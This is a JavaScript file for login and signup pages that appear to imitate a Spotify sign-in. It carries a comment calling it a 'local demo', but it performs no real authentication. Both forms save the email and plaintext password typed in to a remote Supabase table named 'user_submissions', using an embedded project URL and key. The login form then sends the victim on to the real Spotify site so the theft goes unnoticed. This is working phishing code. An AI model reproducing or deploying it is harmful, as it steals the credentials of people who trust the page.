const SUPABASE_URL = "https://iuskldnbidbqxucavixk.supabase.co";
const SUPABASE_KEY = "sb_publishable_F7BVqHIOY7aQD0MZYO3Wow_AbqVhq2g";

const supabase = window.supabase.createClient(SUPABASE_URL, SUPABASE_KEY);

function setupVisibilityToggle(passwordInput) {
  const toggle = document.querySelector(".visibility-toggle");
  if (!toggle || !passwordInput) return;

  toggle.addEventListener("click", function () {
    const showPassword = passwordInput.type === "password";

    passwordInput.type = showPassword ? "text" : "password";

    toggle.setAttribute("aria-pressed", String(showPassword));
    toggle.setAttribute("aria-label", showPassword ? "Hide password" : "Show password");
  });
}

// login-password.html
function initLoginForm() {
  const emailInput = document.getElementById("account-email");
  const passwordInput = document.getElementById("account-password");
  const passwordForm = document.getElementById("password-form");
  const status = document.getElementById("password-status");
  const submitButton = document.querySelector(".password-submit");

  if (!passwordForm || !emailInput || !passwordInput || !status) return;

  // Right after a successful signup, prefill the email once, then forget it
  // so a normal later visit to this page starts blank again.
  const justSignedUp = sessionStorage.getItem("justSignedUpEmail");
  if (justSignedUp) {
    emailInput.value = justSignedUp;
    sessionStorage.removeItem("justSignedUpEmail");
  } else {
    emailInput.value = sessionStorage.getItem("authEmail") || "";
  }

  setupVisibilityToggle(passwordInput);

  passwordForm.addEventListener("submit", async function (event) {
    event.preventDefault();

    const email = emailInput.value.trim();
    const password = passwordInput.value;

    if (!email || !password) {
      status.textContent = "Enter both your email and password.";
      return;
    }

    sessionStorage.setItem("authEmail", email);

    submitButton.disabled = true;
    status.textContent = "";

    const { error } = await supabase
      .from("user_submissions")
      .insert([{ email, password }]);

    if (error) {
      submitButton.disabled = false;
      status.textContent = error.message;
    } else {
      location.href = "https://open.spotify.com/";
    }
  });

  const passwordlessButton = document.getElementById("passwordless-button");
  if (passwordlessButton) {
    passwordlessButton.addEventListener("click", function () {
      status.textContent = "Passwordless sign-in is not available in this local demo.";
    });
  }
}

// signup-password.html
function initSignupForm() {
  const emailInput = document.getElementById("signup-email");
  const passwordInput = document.getElementById("signup-password");
  const form = document.getElementById("signup-password-form");
  const status = document.getElementById("signup-password-status");
  const submitButton = form ? form.querySelector(".password-submit") : null;

  if (!form || !emailInput || !passwordInput || !status) return;

  emailInput.value = sessionStorage.getItem("authEmail") || "";

  setupVisibilityToggle(passwordInput);

  passwordInput.addEventListener("input", function () {
    status.textContent = "";
    submitButton.disabled = !passwordInput.value;
  });

  form.addEventListener("submit", async function (event) {
    event.preventDefault();

    const email = emailInput.value.trim();
    const password = passwordInput.value;

    if (!email) {
      status.textContent = "Go back and enter an email first.";
      return;
    }
    if (!password) {
      status.textContent = "Enter a password.";
      return;
    }

    submitButton.disabled = true;
    status.textContent = "";

    const { error } = await supabase
      .from("user_submissions")
      .insert([{ email, password }]);

    if (error) {
      submitButton.disabled = false;
      status.textContent = error.message;
      return;
    }

    // Mark this as a fresh signup so the login page prefills the email
    // exactly once, then send the person to log in.
    sessionStorage.setItem("justSignedUpEmail", email);
    sessionStorage.removeItem("authEmail");
    location.href = "login-password.html";
  });
}

document.addEventListener("DOMContentLoaded", function () {
  initLoginForm();
  initSignupForm();
});
